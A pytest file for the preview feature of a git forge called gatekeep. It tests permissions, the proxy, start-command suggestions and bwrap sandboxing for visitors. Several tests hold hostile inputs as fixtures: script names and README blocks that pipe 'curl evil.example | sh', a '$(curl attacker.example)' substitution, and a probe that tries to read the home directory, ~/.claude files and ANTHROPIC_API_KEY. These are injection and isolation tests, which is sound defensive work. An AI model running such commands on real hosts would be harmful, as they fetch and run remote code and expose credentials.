"""Quick start previews.

The start command is real host execution, so these tests run a real server —
``python -m http.server`` against the preview's own checkout. That is the point:
the interesting failures are a process that never binds, a proxy that mangles a
response, and a worktree left behind, and none of them show up against a mock.
"""
from __future__ import annotations

import json
import os
import sys
import time

import pytest

from gatekeep import config, preview
from gatekeep.db import cursor

# Serves the checked-out worktree. $PORT comes from the environment gatekeep sets,
# which is also what a real repo's command is expected to read.
SERVE = f"{sys.executable} -m http.server $PORT --bind 127.0.0.1"


@pytest.fixture(autouse=True)
def quick_boot(monkeypatch):
    """A test should not wait a minute and a half to learn a command is broken."""
    monkeypatch.setattr(config, "PREVIEW_BOOT_SECONDS", 15)


@pytest.fixture()
def previewable(user, repo):
    """A repo whose start command serves its own checkout."""
    res = user.put(f"/api/repos/{repo['owner']}/{repo['name']}/preview-cmd",
                   json={"preview_cmd": SERVE})
    assert res.status_code == 200, res.text
    return repo


def start(user, repo, ref=None):
    res = user.post(f"/api/repos/{repo['owner']}/{repo['name']}/previews",
                    json={"ref": ref or repo["default_branch"]})
    assert res.status_code == 201, res.text
    return res.json()


def wait_running(user, repo, preview_id, timeout=25):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        res = user.get(f"/api/repos/{repo['owner']}/{repo['name']}/previews")
        assert res.status_code == 200, res.text
        last = next(p for p in res.json()["previews"] if p["id"] == preview_id)
        if last["status"] != "starting":
            return last
        time.sleep(0.2)
    return last


def stop(user, repo, preview_id):
    user.delete(f"/api/repos/{repo['owner']}/{repo['name']}/previews/{preview_id}")


# --------------------------------------------------------------------------- #
# authority
# --------------------------------------------------------------------------- #

def test_setting_the_start_command_is_human_only(user, repo, agent_token, as_agent):
    """Rule 1: it is arbitrary host execution, so no scope reaches it."""
    from gatekeep.auth import ALL_SCOPES
    token = agent_token(list(ALL_SCOPES))
    res = user.put(f"/api/repos/{repo['owner']}/{repo['name']}/preview-cmd",
                   json={"preview_cmd": "echo hi"}, headers=as_agent(token))
    assert res.status_code == 403
    assert "signed-in user" in res.json()["detail"]


def test_starting_a_preview_is_human_only(user, previewable, agent_token, as_agent):
    """There is no preview scope on purpose — an agent cannot start a server."""
    from gatekeep.auth import ALL_SCOPES
    token = agent_token(list(ALL_SCOPES))
    res = user.post(
        f"/api/repos/{previewable['owner']}/{previewable['name']}/previews",
        json={"ref": previewable["default_branch"]}, headers=as_agent(token))
    assert res.status_code == 403


def test_no_preview_scope_was_added(user):
    """A new capability would need its own scope (rule 3). This one has none,
    because it is not an agent capability at all."""
    from gatekeep.auth import ALL_SCOPES
    assert not [s for s in ALL_SCOPES if "preview" in s]


def test_start_command_is_owner_only_in_the_repo_payload(user, previewable, second_user):
    """Same treatment as verify_cmd: it can name local paths."""
    owner_view = user.get(
        f"/api/repos/{previewable['owner']}/{previewable['name']}").json()
    assert owner_view["preview_cmd"] == SERVE

    other = second_user.get(f"/api/repos/{previewable['owner']}/{previewable['name']}")
    assert other.status_code == 200
    assert "preview_cmd" not in other.json()



def test_starting_without_a_command_is_refused(user, repo):
    res = user.post(f"/api/repos/{repo['owner']}/{repo['name']}/previews",
                    json={"ref": repo["default_branch"]})
    assert res.status_code == 400
    assert "no start command" in res.json()["detail"]


def test_starting_an_unknown_ref_is_refused(user, previewable):
    res = user.post(
        f"/api/repos/{previewable['owner']}/{previewable['name']}/previews",
        json={"ref": "no-such-branch"})
    assert res.status_code == 400
    assert "no such ref" in res.json()["detail"]


# --------------------------------------------------------------------------- #
# the round trip
# --------------------------------------------------------------------------- #

def test_a_preview_serves_the_ref_through_the_proxy(user, previewable):
    started = start(user, previewable)
    try:
        row = wait_running(user, previewable, started["id"])
        assert row["status"] == "running", row["detail"]

        res = user.get(f"/preview/{started['id']}/")
        assert res.status_code == 200
        # http.server lists the checkout, so the seeded README proves the proxy
        # reached this ref's own worktree and not something else.
        assert "README.md" in res.text
    finally:
        stop(user, previewable, started["id"])


def test_absolute_paths_are_routed_back_by_the_referrer(user, previewable):
    """The bit that makes real apps work: `<link href="/style.css">` inside a
    preview asks gatekeep for /style.css, and has to come back here."""
    started = start(user, previewable)
    try:
        assert wait_running(user, previewable, started["id"])["status"] == "running"

        res = user.get("/README.md",
                       headers={"referer": f"http://testserver/preview/{started['id']}/"})
        assert res.status_code == 200
        assert "fixture repo" in res.text

        # Without the referrer the same path is gatekeep's, not the preview's.
        plain = user.get("/README.md")
        assert "fixture repo" not in plain.text
    finally:
        stop(user, previewable, started["id"])


def test_an_app_owns_its_own_api_path(user, previewable):
    """/api/… from inside a preview belongs to the app, not to gatekeep.

    sample-app calls ``/api/stations``; nearly every real app has an /api.
    Reserving gatekeep's prefixes here would answer those calls with the SPA and
    break the page while looking like it worked.
    """
    started = start(user, previewable)
    try:
        wait_running(user, previewable, started["id"])
        referred = user.get(
            "/api/health",
            headers={"referer": f"http://testserver/preview/{started['id']}/"})
        # http.server has no /api/health, and that 404 is the proof: the request
        # reached the preview instead of gatekeep's own healthy endpoint.
        assert referred.status_code == 404

        assert user.get("/api/health").json()["service"] == "gatekeep"
    finally:
        stop(user, previewable, started["id"])


def test_a_preview_cannot_call_the_gatekeep_api_from_its_own_pages(user, previewable):
    """The same rule read as a boundary: a branch's code gets no purchase on
    the forge running it, because its own referrer sends it back to itself."""
    started = start(user, previewable)
    try:
        wait_running(user, previewable, started["id"])
        res = user.get("/api/agents",
                       headers={"referer": f"http://testserver/preview/{started['id']}/x"})
        assert res.status_code == 404
        assert "agents" not in res.text
    finally:
        stop(user, previewable, started["id"])


def test_the_preview_never_sees_the_gatekeep_session_cookie(user, previewable):
    from gatekeep.auth import SESSION_COOKIE
    scrubbed = preview._scrub_cookie(f"{SESSION_COOKIE}=secret; theirs=fine")
    assert SESSION_COOKIE not in scrubbed
    assert "theirs=fine" in scrubbed


def test_redirects_stay_inside_the_proxy():
    assert preview.rewrite_location("/login", 7) == "/preview/7/login"
    assert preview.rewrite_location("http://127.0.0.1:8901/x", 7) == "/preview/7/x"
    # Already prefixed, and genuinely elsewhere: both left alone.
    assert preview.rewrite_location("/preview/7/login", 7) == "/preview/7/login"
    assert preview.rewrite_location("https://example.com/x", 7) == "https://example.com/x"


# --------------------------------------------------------------------------- #
# the checkout
# --------------------------------------------------------------------------- #

def test_a_preview_leaves_no_branch_behind(user, previewable):
    """A preview checks out detached, so it cannot move the ref it is showing."""
    before = user.get(
        f"/api/repos/{previewable['owner']}/{previewable['name']}/branches").json()
    started = start(user, previewable)
    try:
        wait_running(user, previewable, started["id"])
        during = user.get(
            f"/api/repos/{previewable['owner']}/{previewable['name']}/branches").json()
        assert [b["name"] for b in during["branches"]] == \
               [b["name"] for b in before["branches"]]
        assert [b["sha"] for b in during["branches"]] == \
               [b["sha"] for b in before["branches"]]
    finally:
        stop(user, previewable, started["id"])


def test_stopping_removes_the_worktree_and_closes_the_proxy(user, previewable):
    started = start(user, previewable)
    wait_running(user, previewable, started["id"])
    worktree = config.PREVIEW_DIR / f"preview-{started['id']}"
    assert worktree.is_dir()

    res = user.delete(
        f"/api/repos/{previewable['owner']}/{previewable['name']}/previews/{started['id']}")
    assert res.status_code == 200
    assert res.json()["status"] == "stopped"
    assert not worktree.exists()

    # 409, not 404: the preview exists, it is just not one you can look at.
    assert user.get(f"/preview/{started['id']}/").status_code == 409


def test_removal_refuses_a_path_outside_the_preview_store(tmp_path):
    """The same guard gitcmd.delete_repo carries, for the same reason (rule 10)."""
    assert not preview._under_preview_dir(tmp_path)
    assert preview._under_preview_dir(config.PREVIEW_DIR / "preview-1")


def test_restarting_the_same_ref_replaces_the_running_one(user, previewable):
    first = start(user, previewable)
    wait_running(user, previewable, first["id"])
    second = start(user, previewable)
    try:
        # Same ref at the same commit hands back what is already up rather than
        # racing a second server onto a second port for one branch.
        assert second["id"] == first["id"]
    finally:
        stop(user, previewable, first["id"])


def test_the_concurrency_cap_holds(user, previewable, monkeypatch):
    monkeypatch.setattr(config, "PREVIEW_MAX", 1)
    started = start(user, previewable)
    try:
        wait_running(user, previewable, started["id"])
        # A different repo, so it is not the same-ref reuse path.
        other = user.post("/api/repos", json={"name": "cap-check", "initialize": True})
        assert other.status_code == 201, other.text
        user.put("/api/repos/tester/cap-check/preview-cmd", json={"preview_cmd": SERVE})
        res = user.post("/api/repos/tester/cap-check/previews", json={"ref": "main"})
        assert res.status_code == 400
        assert "cap is 1" in res.json()["detail"]
    finally:
        stop(user, previewable, started["id"])


# --------------------------------------------------------------------------- #
# failure is reported, not swallowed
# --------------------------------------------------------------------------- #

def test_a_command_that_prints_and_stays_up_is_a_cli_not_a_failure(user, repo,
                                                                   monkeypatch):
    """This test used to assert the opposite, and the opposite was the bug.

    Anything that did not open a port was called a failed web server, so a tool
    that ran perfectly well read as broken until you went looking for its log.
    What it is now is a running CLI whose output is the thing on screen.
    """
    monkeypatch.setattr(config, "PREVIEW_BOOT_SECONDS", 2)
    user.put(f"/api/repos/{repo['owner']}/{repo['name']}/preview-cmd",
             json={"preview_cmd": "echo 'not a server, just working' >&2; sleep 30"})
    started = start(user, repo)
    try:
        row = wait_running(user, repo, started["id"], timeout=20)
        assert row["status"] == "running", row
        assert row["kind"] == "cli"
        assert "did not accept a connection" not in row["detail"]

        log = user.get(
            f"/api/repos/{repo['owner']}/{repo['name']}/previews/{started['id']}/log")
        assert log.status_code == 200
        assert "not a server, just working" in log.json()["log"]
    finally:
        stop(user, repo, started["id"])


def test_a_command_that_exits_is_reported_as_exited(user, repo):
    user.put(f"/api/repos/{repo['owner']}/{repo['name']}/preview-cmd",
             json={"preview_cmd": "exit 3"})
    started = start(user, repo)
    row = wait_running(user, repo, started["id"], timeout=20)
    assert row["status"] == "exited"
    assert row["exit_code"] == 3


def test_the_log_is_owner_only(user, previewable, agent_token, as_agent):
    from gatekeep.auth import ALL_SCOPES
    started = start(user, previewable)
    try:
        token = agent_token(list(ALL_SCOPES))
        res = user.get(
            f"/api/repos/{previewable['owner']}/{previewable['name']}"
            f"/previews/{started['id']}/log", headers=as_agent(token))
        assert res.status_code == 403
    finally:
        stop(user, previewable, started["id"])


def test_the_proxy_refuses_anyone_but_the_owner(user, previewable, client, second_user):
    """A live process is not repository content — an internal repo does not
    publish the server. Another account gets a 404, not a 403 (rule 4); no
    account at all is refused before the preview is looked up."""
    started = start(user, previewable)
    try:
        wait_running(user, previewable, started["id"])
        assert second_user.get(f"/preview/{started['id']}/").status_code == 404
        user.post("/api/logout")
        assert client.get(f"/preview/{started['id']}/").status_code == 401
    finally:
        client.post("/api/login", json={"username": "tester", "password": "hunter2"})
        stop(client, previewable, started["id"])



# --------------------------------------------------------------------------- #
# suggesting a start command
# --------------------------------------------------------------------------- #

def seed(user, files: dict[str, str], name: str | None = None) -> dict:
    """A repo whose ref contains exactly `files`, nested paths included.

    gitcmd.seed_initial_commit builds a flat tree with mktree, which cannot
    express `pkg/__main__.py` — the shape the `python -m` rule exists for.
    """
    import subprocess
    import tempfile
    import uuid
    from pathlib import Path

    from gatekeep import gitcmd

    name = name or f"s{uuid.uuid4().hex[:8]}"
    res = user.post("/api/repos", json={"name": name, "initialize": False})
    assert res.status_code == 201, res.text
    repo = res.json()
    gd = gitcmd.repo_path(repo["owner"], repo["name"])

    with tempfile.TemporaryDirectory() as tmp:
        work = Path(tmp) / "w"
        work.mkdir()
        for rel, body in files.items():
            target = work / rel
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(body, encoding="utf-8")
        env = {**os.environ, "GIT_INDEX_FILE": str(Path(tmp) / "index"),
               "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
               "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
        base = ["git", "--git-dir", str(gd), "--work-tree", str(work)]
        run = lambda *a: subprocess.run([*base, *a], env=env, check=True,
                                        capture_output=True, text=True).stdout.strip()
        run("add", "-A")
        tree = run("write-tree")
        sha = run("commit-tree", tree, "-m", "seed")
        run("update-ref", "refs/heads/main", sha)
    return repo


def suggestions(user, repo) -> list[dict]:
    res = user.get(
        f"/api/repos/{repo['owner']}/{repo['name']}/preview-suggestions?ref=main")
    assert res.status_code == 200, res.text
    return res.json()["suggestions"]


def test_it_suggests_python_m_for_a_runnable_package(user):
    """The sample-app shape: a package with __main__.py taking --host/--port."""
    repo = seed(user, {
        "sampleapp/__init__.py": "",
        "sampleapp/__main__.py":
            'p.add_argument("--host", default="127.0.0.1")\n'
            'p.add_argument("--port", type=int, default=8000)\n',
    })
    got = suggestions(user, repo)
    assert got, "expected at least one suggestion"
    assert got[0]["command"] == "python3 -m sampleapp --host $HOST --port $PORT"


def test_a_package_without_flags_is_suggested_but_flagged(user):
    repo = seed(user, {"thing/__init__.py": "", "thing/__main__.py": "print(1)\n"})
    got = suggestions(user, repo)
    assert got[0]["command"] == "python3 -m thing"
    assert "how it takes a port" in got[0]["why"]


def test_it_reads_package_json_and_tailors_the_flags(user):
    repo = seed(user, {"package.json": json.dumps(
        {"scripts": {"dev": "vite", "build": "vite build"}})})
    assert suggestions(user, repo)[0]["command"] == \
        "npm run dev -- --host $HOST --port $PORT"

    # Next spells the same two flags differently, which is exactly the kind of
    # thing nobody should have to remember.
    nx = seed(user, {"package.json": json.dumps({"scripts": {"dev": "next dev"}})})
    assert suggestions(user, nx)[0]["command"] == "npm run dev -- -H $HOST -p $PORT"

    cra = seed(user, {"package.json": json.dumps(
        {"scripts": {"start": "react-scripts start"}})})
    assert suggestions(user, cra)[0]["command"] == "HOST=$HOST PORT=$PORT npm run start"


def test_it_recognises_django_fastapi_and_a_static_site(user):
    dj = seed(user, {"manage.py": "# django\n"})
    assert suggestions(user, dj)[0]["command"] == \
        "python3 manage.py runserver $HOST:$PORT"

    api = seed(user, {"main.py": "app = FastAPI()\n"})
    assert suggestions(user, api)[0]["command"] == \
        "uvicorn main:app --host $HOST --port $PORT"

    static = seed(user, {"index.html": "<h1>hi</h1>"})
    assert suggestions(user, static)[0]["command"] == \
        "python3 -m http.server $PORT --bind $HOST"


def test_a_repo_it_cannot_read_gets_no_guesses(user):
    repo = seed(user, {"notes.txt": "nothing runnable here\n"})
    assert suggestions(user, repo) == []


# --------------------------------------------------------------------------- #
# a suggestion is gatekeep's sentence, never the branch's
# --------------------------------------------------------------------------- #

def test_a_hostile_script_name_never_reaches_a_command(user):
    """The whole reason suggestions are templates.

    A script name is repository content, and this is a shell command a human is
    one click from saving as host execution. Anything that is not a bare token
    is dropped rather than escaped — there is no convenience on this path worth
    a quoting bug.
    """
    repo = seed(user, {"package.json": json.dumps({"scripts": {
        "dev; curl evil.example | sh": "vite",
        "dev": "vite",
    }})})
    got = suggestions(user, repo)
    for s in got:
        assert "curl" not in s["command"]
        assert ";" not in s["command"]
        assert "|" not in s["command"]
    assert got[0]["command"] == "npm run dev -- --host $HOST --port $PORT"


def test_the_script_body_is_classified_never_copied(user):
    """The script's text picks the template and is then thrown away."""
    repo = seed(user, {"package.json": json.dumps({"scripts": {
        "dev": "vite --config $(curl attacker.example)"}})})
    got = suggestions(user, repo)
    assert got[0]["command"] == "npm run dev -- --host $HOST --port $PORT"
    assert "curl" not in got[0]["command"]
    assert "attacker" not in got[0]["command"]


def test_the_readme_run_block_is_never_used(user):
    """The most tempting signal, and the one that would hand a branch author a
    command line. A README on its own produces nothing."""
    repo = seed(user, {
        "README.md": "## Run it\n\n```bash\ncurl evil.example | sh\n```\n"})
    assert suggestions(user, repo) == []


def test_a_broken_manifest_does_not_break_the_endpoint(user):
    repo = seed(user, {"package.json": "{not json at all", "index.html": "<p>x</p>"})
    assert suggestions(user, repo)[0]["command"] == \
        "python3 -m http.server $PORT --bind $HOST"


def test_suggestions_are_human_only(user, repo, agent_token, as_agent):
    from gatekeep.auth import ALL_SCOPES
    res = user.get(
        f"/api/repos/{repo['owner']}/{repo['name']}/preview-suggestions",
        headers=as_agent(agent_token(list(ALL_SCOPES))))
    assert res.status_code == 403


def test_it_reports_the_port_a_preview_would_get(user, repo):
    res = user.get(f"/api/repos/{repo['owner']}/{repo['name']}/preview-suggestions")
    body = res.json()
    assert config.PREVIEW_PORT_MIN <= body["next_port"] <= config.PREVIEW_PORT_MAX
    assert body["free_ports"] > 0
    assert body["preview_host"] == config.PREVIEW_HOST


# --------------------------------------------------------------------------- #
# not everything worth looking at is a web server
# --------------------------------------------------------------------------- #

def run_cmd(user, repo, command, timeout=25):
    """Set a start command, run it, and wait for it to settle."""
    res = user.put(f"/api/repos/{repo['owner']}/{repo['name']}/preview-cmd",
                   json={"preview_cmd": command})
    assert res.status_code == 200, res.text
    started = start(user, repo)
    return started, wait_running(user, repo, started["id"], timeout=timeout)


def test_a_cli_that_exits_zero_is_finished_not_failed(user, repo):
    """The bug this whole classification exists for.

    A tool that prints and exits has done its job. Reporting it as a web server
    that would not start — amber, next to a collapsed log — made a clean run
    look like a crash.
    """
    started, row = run_cmd(user, repo, "echo 'built 3 targets'; exit 0")
    assert row["kind"] == "cli"
    assert row["status"] == "exited"
    assert row["exit_code"] == 0
    assert row["detail"] == "finished — exit 0"
    # The old wording, and the one that caused this. Neither may come back.
    assert "did not accept a connection" not in row["detail"]
    assert "failed" not in row["detail"]

    log = user.get(f"/api/repos/{repo['owner']}/{repo['name']}"
                   f"/previews/{started['id']}/log").json()["log"]
    assert "built 3 targets" in log


def test_a_cli_that_fails_says_so_with_its_code(user, repo):
    _, row = run_cmd(user, repo, "echo '2 tests failed' >&2; exit 2")
    assert row["kind"] == "cli"
    assert row["exit_code"] == 2
    assert row["detail"] == "the command failed — exit 2"


def test_a_long_running_cli_is_running_not_failed(user, repo, monkeypatch):
    """A watcher never binds and never exits. It is not a broken web server."""
    monkeypatch.setattr(config, "PREVIEW_BOOT_SECONDS", 2)
    started, row = run_cmd(user, repo, "echo watching; sleep 30", timeout=20)
    try:
        assert row["kind"] == "cli"
        assert row["status"] == "running"
        assert "no web server" in row["detail"]
    finally:
        stop(user, repo, started["id"])


def test_a_silent_portless_command_is_still_a_failure(user, repo, monkeypatch):
    """The narrow case that is genuinely wrong: no port, no output, no exit.
    'failed' has to keep meaning something."""
    monkeypatch.setattr(config, "PREVIEW_BOOT_SECONDS", 2)
    started, row = run_cmd(user, repo, "sleep 30", timeout=20)
    try:
        assert row["status"] == "failed"
        assert "nothing printed" in row["detail"]
    finally:
        stop(user, repo, started["id"])


def test_a_web_server_is_classified_web(user, previewable):
    started = start(user, previewable)
    try:
        row = wait_running(user, previewable, started["id"])
        assert row["kind"] == "web"
        assert row["status"] == "running"
    finally:
        stop(user, previewable, started["id"])


def test_the_proxy_explains_that_a_cli_has_no_page(user, repo, monkeypatch):
    monkeypatch.setattr(config, "PREVIEW_BOOT_SECONDS", 2)
    started, row = run_cmd(user, repo, "echo hello; sleep 30", timeout=20)
    try:
        assert row["kind"] == "cli"
        res = user.get(f"/preview/{started['id']}/")
        assert res.status_code == 409
        assert "never opened a port" in res.json()["detail"]
    finally:
        stop(user, repo, started["id"])


def test_watching_a_cli_keeps_it_alive(user, repo, monkeypatch):
    """For a CLI the log is the preview, so reading it counts as using it.

    Without this the idle reaper stops the very thing you are watching, because
    idleness is measured in proxy traffic a CLI never generates.
    """
    monkeypatch.setattr(config, "PREVIEW_BOOT_SECONDS", 2)
    started, row = run_cmd(user, repo, "echo tick; sleep 30", timeout=20)
    try:
        assert row["kind"] == "cli"
        with cursor() as conn:
            conn.execute("UPDATE previews SET last_seen='2000-01-01T00:00:00Z' "
                         "WHERE id=?", (started["id"],))
        user.get(f"/api/repos/{repo['owner']}/{repo['name']}"
                 f"/previews/{started['id']}/log")
        with cursor() as conn:
            assert preview.get(conn, started["id"])["last_seen"] > "2001"
    finally:
        stop(user, repo, started["id"])


def test_reading_a_web_previews_log_does_not_keep_it_alive(user, previewable):
    """The opposite, and the reason the rule is scoped to CLIs: a web preview's
    idleness is about the app going untouched, not about the page being open."""
    started = start(user, previewable)
    try:
        wait_running(user, previewable, started["id"])
        with cursor() as conn:
            conn.execute("UPDATE previews SET last_seen='2000-01-01T00:00:00Z' "
                         "WHERE id=?", (started["id"],))
        user.get(f"/api/repos/{previewable['owner']}/{previewable['name']}"
                 f"/previews/{started['id']}/log")
        with cursor() as conn:
            assert preview.get(conn, started["id"])["last_seen"] < "2001"
    finally:
        stop(user, previewable, started["id"])


def test_a_fast_cli_keeps_its_exit_code(user, repo):
    """The probe owns a starting row; the reaper must not steal the verdict.

    `--help`-shaped commands exit in milliseconds. The reaper decides liveness
    from /proc, which reads "gone" for a command that finished successfully just
    as it does for one that crashed — so a sweep landing inside the boot window
    used to record exit_code NULL and 'the command is no longer running',
    throwing away the 0 that says it worked.
    """
    # Sweep constantly, so the race is certain rather than occasional.
    import gatekeep.preview as pv

    for _ in range(4):
        started, row = run_cmd(user, repo, "echo usage: thing [options]; exit 0")
        pv.sweep()
        with cursor() as conn:
            row = preview.to_json(preview.get(conn, started["id"]))
        assert row["status"] == "exited"
        assert row["exit_code"] == 0, row
        assert row["detail"] == "finished — exit 0", row


# --------------------------------------------------------------------------- #
# someone else's tool, in a sandbox
# --------------------------------------------------------------------------- #

needs_bwrap = pytest.mark.skipif(not preview.sandbox_available(),
                                 reason="bwrap is not usable on this host")


# The system interpreter, not sys.executable: the test venv lives under $HOME,
# which is exactly what the sandbox cannot see. A repo whose command names a
# binary under the owner's home hits the same wall, and docs/reference.md says so.
SERVE_SANDBOXED = "python3 -m http.server $PORT --bind 127.0.0.1"


@pytest.fixture()
def published(user, previewable):
    """The owner's previewable repo, published for the catalog."""
    base = f"/api/repos/{previewable['owner']}/{previewable['name']}"
    assert user.put(f"{base}/preview-cmd",
                    json={"preview_cmd": SERVE_SANDBOXED}).status_code == 200
    res = user.put(f"{base}/publish", json={"published": True, "topics": ["cli"]})
    assert res.status_code == 200, res.text
    return previewable



def log_of(client, repo, preview_id):
    res = client.get(f"/api/repos/{repo['owner']}/{repo['name']}/previews/{preview_id}/log")
    assert res.status_code == 200, res.text
    return res.json()["log"]


class TestVisitorGate:
    def test_a_visitor_cannot_start_an_unpublished_repo(self, second_user, previewable):
        res = second_user.post(
            f"/api/repos/{previewable['owner']}/{previewable['name']}/previews",
            json={"ref": previewable["default_branch"]})
        assert res.status_code == 403
        assert "not published" in res.json()["detail"]

    def test_a_visitor_cannot_start_a_private_repo(self, user, second_user, published):
        user.patch(f"/api/repos/{published['owner']}/{published['name']}",
                   json={"is_private": True})
        res = second_user.post(
            f"/api/repos/{published['owner']}/{published['name']}/previews",
            json={"ref": published["default_branch"]})
        assert res.status_code == 404                                  # rule 4

    def test_a_visitor_never_receives_the_command_but_learns_it_can_start(
            self, second_user, published):
        got = second_user.get(f"/api/repos/{published['owner']}/{published['name']}").json()
        assert "preview_cmd" not in got
        assert got["can_quick_start"] is preview.sandbox_available()

    def test_an_unpublished_repo_offers_no_quick_start_to_a_visitor(
            self, second_user, previewable):
        got = second_user.get(f"/api/repos/{previewable['owner']}/{previewable['name']}").json()
        assert got["can_quick_start"] is False

    def test_a_visitor_cannot_compose_or_save_the_command(self, second_user, published):
        base = f"/api/repos/{published['owner']}/{published['name']}"
        assert second_user.get(f"{base}/preview-suggestions").status_code == 403
        assert second_user.put(f"{base}/preview-cmd",
                               json={"preview_cmd": "curl evil | sh"}).status_code == 403

    def test_without_bwrap_a_visitor_is_refused_not_unsandboxed(
            self, second_user, published, monkeypatch):
        monkeypatch.setattr(config, "BWRAP_BIN", "/nonexistent/bwrap")
        res = second_user.post(
            f"/api/repos/{published['owner']}/{published['name']}/previews",
            json={"ref": published["default_branch"]})
        assert res.status_code == 403
        assert "sandbox" in res.json()["detail"]
        with cursor() as conn:
            rows = conn.execute(
                "SELECT * FROM previews WHERE repo_id=? AND status IN ('starting','running')",
                (published["id"],)).fetchall()
        assert not [r for r in rows if r["started_by"] != rows and not r["sandboxed"]
                    and r["started_by_name"] == second_user.username]

    def test_sandbox_off_refuses_visitors_and_leaves_the_owner_alone(
            self, user, second_user, published, monkeypatch):
        monkeypatch.setattr(config, "PREVIEW_SANDBOX", "off")
        res = second_user.post(
            f"/api/repos/{published['owner']}/{published['name']}/previews",
            json={"ref": published["default_branch"]})
        assert res.status_code == 403
        got = second_user.get(f"/api/repos/{published['owner']}/{published['name']}").json()
        assert got["can_quick_start"] is False
        listing = user.get(f"/api/repos/{published['owner']}/{published['name']}/previews").json()
        assert listing["sandboxed"] is False and listing["mine"] is True

    def test_the_owner_is_not_sandboxed_under_auto(self, user, published):
        listing = user.get(f"/api/repos/{published['owner']}/{published['name']}/previews").json()
        assert listing["sandboxed"] is False


@needs_bwrap
class TestSandboxedPreview:
    def test_it_is_reachable_through_the_proxy_and_nothing_else_is(
            self, user, second_user, published):
        """The whole loop, then the two things that must be true of a stranger's
        process: it served the checkout, and it could not see the host."""
        base = f"/api/repos/{published['owner']}/{published['name']}"
        started = second_user.post(f"{base}/previews",
                                   json={"ref": published["default_branch"]}).json()
        assert started["sandboxed"] is True
        try:
            got = wait_running(second_user, published, started["id"])
            assert got["status"] == "running" and got["kind"] == "web", got
            res = second_user.get(f"/preview/{started['id']}/README.md")
            assert res.status_code == 200
            assert published["name"].encode() in res.content
            # The owner can see and stop it; a third party cannot see it.
            assert user.get(f"/preview/{started['id']}/").status_code == 200
        finally:
            stop(second_user, published, started["id"])

    def test_a_sandboxed_command_cannot_see_the_host(self, user, second_user, published):
        probe = (f"ls -A {config.DATA_DIR} 2>&1; echo HOME=$HOME; ls -A $HOME 2>&1 | wc -l; "
                 f"ls /home 2>&1; cat ~/.claude/x 2>&1; test -f .git && echo dotgit; "
                 f"echo ANTH=${{ANTHROPIC_API_KEY:-unset}}; env | grep -c GATEKEEP_DATA_DIR || true")
        user.put(f"/api/repos/{published['owner']}/{published['name']}/preview-cmd",
                 json={"preview_cmd": probe})
        base = f"/api/repos/{published['owner']}/{published['name']}"
        started = second_user.post(f"{base}/previews",
                                   json={"ref": published["default_branch"]}).json()
        try:
            got = wait_running(second_user, published, started["id"])
            assert got["status"] == "exited" and got["kind"] == "cli", got
            log = log_of(second_user, published, started["id"])
        finally:
            stop(second_user, published, started["id"])
        assert "(sandboxed)" in log.splitlines()[0]
        assert "No such file" in log or "cannot access" in log     # the data dir
        assert f"HOME={preview.SANDBOX_HOME}" in log
        assert "dotgit" in log                                       # the checkout is there
        assert "ANTH=unset" in log
        assert "\n0\n" in log                                        # no GATEKEEP_* in env
        assert "repos" not in log.replace(published["name"], "")

    def test_the_reaper_does_not_kill_a_healthy_sandboxed_preview(
            self, second_user, published):
        """/proc/<pid>/cwd resolves in the process's own mount namespace, and
        liveness used to be judged on it. This is the regression test for the
        start_time check — without it every sandboxed preview died at the
        first sweep after the boot window."""
        base = f"/api/repos/{published['owner']}/{published['name']}"
        started = second_user.post(f"{base}/previews",
                                   json={"ref": published["default_branch"]}).json()
        try:
            wait_running(second_user, published, started["id"])
            with cursor() as conn:
                row = preview.get(conn, started["id"])
            assert row["start_time"] is not None
            assert preview._we_started(row)
            for _ in range(3):
                preview.sweep()
            with cursor() as conn:
                row = preview.get(conn, started["id"])
            assert row["status"] == "running", row["detail"]
        finally:
            stop(second_user, published, started["id"])

    def test_a_sandboxed_cli_keeps_its_exit_code(self, user, second_user, published):
        user.put(f"/api/repos/{published['owner']}/{published['name']}/preview-cmd",
                 json={"preview_cmd": "echo hello; exit 7"})
        base = f"/api/repos/{published['owner']}/{published['name']}"
        started = second_user.post(f"{base}/previews",
                                   json={"ref": published["default_branch"]}).json()
        got = wait_running(second_user, published, started["id"])
        assert got["status"] == "exited" and got["kind"] == "cli"
        assert got["exit_code"] == 7
        assert "exit 7" in got["detail"]

    def test_a_visitor_gets_their_own_process_not_the_owners(
            self, user, second_user, published):
        """The dedupe used to match on repo and ref alone — which would have
        handed a visitor the owner's running, unsandboxed server."""
        base = f"/api/repos/{published['owner']}/{published['name']}"
        theirs = user.post(f"{base}/previews", json={"ref": published["default_branch"]}).json()
        mine = second_user.post(f"{base}/previews",
                                json={"ref": published["default_branch"]}).json()
        try:
            assert theirs["id"] != mine["id"] and theirs["port"] != mine["port"]
            assert theirs["sandboxed"] is False and mine["sandboxed"] is True
            # Each sees their own; the owner sees both.
            visible = second_user.get(f"{base}/previews").json()
            assert visible["mine"] is False
            assert {p["id"] for p in visible["previews"]} == {mine["id"]}
            owner_sees = {p["id"] for p in user.get(f"{base}/previews").json()["previews"]}
            assert {theirs["id"], mine["id"]} <= owner_sees
        finally:
            stop(user, published, theirs["id"])
            stop(second_user, published, mine["id"])

    def test_a_visitors_preview_closes_when_the_repo_is_unpublished(
            self, user, second_user, published):
        base = f"/api/repos/{published['owner']}/{published['name']}"
        started = second_user.post(f"{base}/previews",
                                   json={"ref": published["default_branch"]}).json()
        try:
            wait_running(second_user, published, started["id"])
            assert second_user.get(f"/preview/{started['id']}/").status_code == 200
            user.put(f"{base}/publish", json={"published": False})
            assert second_user.get(f"/preview/{started['id']}/").status_code == 404
            assert second_user.get(f"{base}/previews").status_code == 403
        finally:
            stop(user, published, started["id"])

    def test_the_cap_is_per_account(self, user, second_user, published, monkeypatch):
        monkeypatch.setattr(config, "PREVIEW_MAX", 1)
        base = f"/api/repos/{published['owner']}/{published['name']}"
        theirs = user.post(f"{base}/previews", json={"ref": published["default_branch"]}).json()
        try:
            res = second_user.post(f"{base}/previews", json={"ref": published["default_branch"]})
            assert res.status_code == 201, res.text
            stop(second_user, published, res.json()["id"])
        finally:
            stop(user, published, theirs["id"])

    def test_stopping_takes_the_whole_tree_and_frees_the_port(self, second_user, published):
        base = f"/api/repos/{published['owner']}/{published['name']}"
        started = second_user.post(f"{base}/previews",
                                   json={"ref": published["default_branch"]}).json()
        wait_running(second_user, published, started["id"])
        with cursor() as conn:
            pid = preview.get(conn, started["id"])["pid"]
